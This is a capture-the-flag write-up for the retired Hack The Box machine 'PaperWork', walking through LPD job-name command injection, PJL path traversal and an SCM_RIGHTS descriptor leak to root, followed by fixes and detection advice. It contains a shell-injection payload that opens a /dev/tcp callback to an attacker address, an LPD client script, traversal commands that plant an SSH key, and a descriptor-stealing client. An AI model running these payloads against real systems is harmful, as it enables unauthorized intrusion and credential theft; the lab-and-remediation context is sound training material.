---
id: "HTB-2026-PAPERWORK"
title: "HTB PaperWork Writeup: LPD Injection (Easy Linux)"
seoTitle: "HTB PaperWork Writeup: LPD Injection"
seoDescription: "HTB PaperWork (paperwork.htb) writeup, Easy Linux: LPD job-name command injection, PJL path traversal to archivist, then an SCM_RIGHTS fd leak to root."
excerpt: "HTB PaperWork (paperwork.htb) writeup, Easy Linux: LPD job-name command injection, PJL path traversal to archivist, then an SCM_RIGHTS fd leak to root."
date: "2026-07-11"
updated: "2026-12-08"
retired: "2026-10-15"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "EASY", "LPD", "PJL", "PATH-TRAVERSAL", "SCM-RIGHTS"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "EASY"
icon: "Terminal"
author: "0x7CC"
published: true
---



## Three services, three boundaries

The chain is **archive processor download → command injection in the LPD job name → `lp` shell → path traversal in a local PJL service → `user.txt` read, then `archivist`'s SSH key → `SCM_RIGHTS` file-descriptor leak from `paperwork-daemon` → administrator password → `su root`**. Each step changes identity: `lp` for the print service, `archivist` for the PJL service and for SSH, then root. Reading a file through a service is not executing a command as its owner, and receiving a file descriptor is not yet becoming root: a `su` authentication is still required.

`paperwork.htb` is the lab host. `<ATTACKER_IP>` is the test workstation's address on the lab VPN. The flags, the administrator password and the public key have been removed. The commands apply only to the authorized machine.

## Read the code the target hands out

TCP discovery shows SSH, HTTP and a custom service named `Archive_Printer` on port 1515. The HTTP service redirects to `paperwork.htb`, which must be resolved locally before opening the site. The home page advertises compliance with RFC 1179, an `archive_intake` queue and an internal processor, `paperwork-archive-v1.02`. RFC 1179 describes LPD, the old Unix network printing protocol: a client sends a command, then a control file describing the job, which includes an `H` line, a `P` line and a `J` line carrying the job name.

The page also offers the archive processor for download:

```bash
curl -O http://paperwork.htb/download/archive
unzip archive
sed -n '1,240p' server.py
```

This is the step that shapes everything that follows. Rather than guessing a vulnerability from a banner, the implementation can be read directly. The code extracts the `J` field from the control file and inserts it into a shell command:

```python
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

**The concept.** With `shell=True`, Python does not launch `echo` directly: it passes the whole string to a shell, which interprets it. An f-string inserts `job_name` as-is. If that name contains a single quote, it can close the single-quoted string opened by the code, and what follows can become a new command. The flaw is therefore not the log write, but the fact that data coming from the network is treated as shell syntax.

## Inject a command into the job name

The job name used in the lab has this form:

```text
x'; bash -c "id >& /dev/tcp/<ATTACKER_IP>/4444"; echo '
```

Here is the final command, obtained by replacing `{job_name}` with this name:

```bash
echo 'Archive: x'; bash -c "id >& /dev/tcp/<ATTACKER_IP>/4444"; echo '' >> /tmp/archive.log
```

The first `'` in the name closes the string opened by `echo 'Archive: `, `;` starts a new command, `bash -c` with the `/dev/tcp` redirection opens a callback connection to the test workstation, and the final `echo '` absorbs the trailing ` >> /tmp/archive.log` of the original command.

The job is sent to the LPD service with a small Python client that follows the protocol: a receive-job command (`\x02`) followed by the queue name, then the control file containing the `H`, `P` and `J` lines.

```python
content = f"Hlocalhost\nPuser\nJ{job}\n".encode()

s = socket.create_connection((host, port), timeout=5)
s.sendall(b"\x02" + queue.encode() + b"\n")
s.recv(1)
s.sendall(b"\x02" + str(len(content)).encode() + b" cfA001localhost\n")
s.recv(1)
s.sendall(content + b"\x00")
s.close()
```

With a listener on the VPN interface, the callback connection returns:

```text
uid=7(lp) gid=7(lp) groups=7(lp)
```

This result establishes two things: the injected code ran, and it ran as `lp`, the service's identity, not as root. If no connection arrives, check the listener, the callback address, then the balance of single quotes in the job name before concluding that the injection fails.

## Traverse the filesystem through PJL

Local enumeration from the `lp` context reveals a second service, running as `archivist` and listening on loopback only:

```text
archivist /usr/bin/python3 /home/archivist/printer/jetdirect.py 9100 /home/archivist/printer/ /home/archivist/printer/logs/commands.log
127.0.0.1:9100 LISTEN
```

Port 9100 is the JetDirect port, HP's raw printing protocol. PJL (Printer Job Language) is the command language that goes with it; some printers expose a small filesystem through it. A first identification command confirms that the service responds:

```bash
printf '@PJL INFO ID\r\n' | nc 127.0.0.1 9100
```

```text
HP LASERJET 4ML
```

The `FSDIRLIST` command lists a directory. With `NAME="0:\\..\\"`, it moves up one level:

```text
@PJL FSDIRLIST NAME="0:\\..\\" ENTRY=1 COUNT=50
```

The response contains `.bashrc`, `.ssh` and `user.txt`, that is, the contents of `archivist`'s home directory, above `/home/archivist/printer/`.

**The concept.** A path traversal appears when a service builds a path from user input without checking that the result stays inside the intended directory. Here, the handler "normalizes paths without preventing `..` traversal". The `0:` prefix of the paths does not block this upward move.

Watch the meaning of the names. In this service, `FSUPLOAD` **reads** a file from the server and returns it to the client, while `FSDOWNLOAD` **writes** a file on the server. `FSUPLOAD` thus reads `user.txt`:

```text
@PJL FSUPLOAD NAME="0:\\..\\user.txt" OFFSET=0
```

This is a read through the service, which runs as `archivist`. It does not yet give an `archivist` session.

The service code shows that `FSDOWNLOAD` only requires `NAME` followed by `SIZE`:

```python
m = re.search(r'NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)', command, re.I)
```

The same traversal can therefore be used to write an SSH public key into `~archivist/.ssh/authorized_keys`:

```text
@PJL FSDOWNLOAD FORMAT:BINARY NAME="0:\\..\\.ssh\\authorized_keys" SIZE=<key_length>
<public_key>
```

SSH then accepts the matching key:

```bash
ssh -i id_ed25519 archivist@paperwork.htb
```

```text
uid=1000(archivist) gid=1000(archivist) groups=1000(archivist)
```

Reading a file and writing a key are two distinct capabilities of the same flaw. The second turns a traversal into interactive access, because SSH trusts the contents of `authorized_keys`.

## Understand the SCM_RIGHTS file-descriptor leak

`paperwork-daemon` is a Python service run by root:

```text
root /usr/bin/python3 /usr/bin/paperwork-daemon
```

At startup, it opens an administrator configuration file:

```python
admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)
```

It also exposes a Unix socket, `/run/paperwork/mgmt.sock`, accessible to the `archivist` group:

```python
s.bind(socket_path)
os.chmod(socket_path, 0o660)
os.chown(socket_path, 0, 1000)
```

**The concept.** On Unix, a file descriptor is an entry in a process's table of open files. Unix sockets can pass a descriptor from one process to another through `SCM_RIGHTS` ancillary data. The receiver then gets a **new descriptor pointing to the same open file**, with the rights the sender had at the time of opening. The on-disk permissions of the file are not rechecked on receipt. If a root process has opened a root-only file and passes its descriptor to an ordinary user, that user can read it.

In the lab, this is what the daemon does. If the printer command log contains `FSQUERY`, `FSUPLOAD` or `FSDOWNLOAD`, the daemon sends the client two descriptors: the one for the log and the one for the already-open administrator configuration.

```python
if any(trigger in content for trigger in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"]):
 return True

evidence_bundle = array.array("i", [log_fd, admin_fd])
conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])
```

The client used as `archivist` connects to the socket, retrieves the descriptors from the ancillary data and reads their contents:

```python
sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect("/run/paperwork/mgmt.sock")

fds = array.array("i")
msg, ancdata, flags, addr = sock.recvmsg(4096, socket.CMSG_LEN(8))

for level, typ, data in ancdata:
 if level == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
 fds.frombytes(data[:len(data) - (len(data) % fds.itemsize)])

for fd in fds:
 os.lseek(fd, 0, 0)
 print(os.read(fd, 4096).decode(errors="replace"))
```

The second descriptor contains the administrator password:

```text
ADMIN_PASSWORD=<ADMIN_PASSWORD>
```

This password works with `su` to root:

```bash
printf '<ADMIN_PASSWORD>\n' | su -c 'id; cat /root/root.txt' root
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

The descriptor leak is a secret disclosure. The move to root only happens at the `su` authentication, which succeeds here.

## Distinguish what each step proves

| Step | Observation in the notes | What remains to be shown |
| --- | --- | --- |
| Processor code | `server.py` inserts `job_name` into a `shell=True` command. | Nothing more at this stage: execution is proven by the next step. |
| LPD injection | The callback connection returns `uid=7(lp)`. | Root execution: the identity obtained is `lp`. |
| PJL traversal | `FSDIRLIST` with `..` lists `archivist`'s home directory. | An `archivist` shell. |
| PJL write | A public key is written into `authorized_keys`, then SSH works. | Rights beyond those of `archivist`. |
| SCM_RIGHTS | The second descriptor contains `ADMIN_PASSWORD`. | That this password opens a root session. |
| `su` | `uid=0(root)`. | — |

## Fix and retest

**LPD injection.** Stop going through a shell: write the log line with Python's own I/O, or call `subprocess.Popen([...])` with an argument list and without `shell=True`. The retest sends a job name containing shell metacharacters: it must appear literally in the log, without execution.

**PJL traversal.** After joining the requested path to the root directory and normalizing it, check that the result stays under that root, for example with `os.path.commonpath`. Restricting network access to the PJL service, already limited to `127.0.0.1`, is not enough here, since a local `lp` shell can reach it. The retest checks that a listing, a read and a write using `..` are refused, while legitimate commands inside `/home/archivist/printer/` still work.

**Descriptor leak.** Never pass a client with fewer privileges a descriptor that root opened on a sensitive file. If the client needs the log, send it a copy of the contents, not the descriptor, and never attach the administrator configuration descriptor to it. Also review the trigger condition: it depends on the contents of a printer command log, which makes it a poor authorization criterion. The notes quote the daemon logic that returns true when the log contains `FSQUERY`, `FSUPLOAD`, or `FSDOWNLOAD`, then builds an `evidence_bundle` of file descriptors and passes it to `conn.sendmsg` with `SCM_RIGHTS`.

**Secrets.** Rotate the exposed administrator password. Remove the SSH key added to `archivist`'s `authorized_keys`.

On the detection side, monitor LPD job names containing shell metacharacters, PJL commands containing `..`, writes to `authorized_keys`, and connections to the `/run/paperwork/mgmt.sock` socket from a non-administrator account.

## References

- Lab notes: `rstride/htb` `box/linux/easy/paperwork/`
- [HavocSec — HTB Paperwork](https://havocsec.dev/pentesting/hackthebox/htb-paperwork-complete-writeup---lpd-command-injection-pjl-path-traversal--scm_rights-fd-leak) (retirement: 15 Oct 2026)
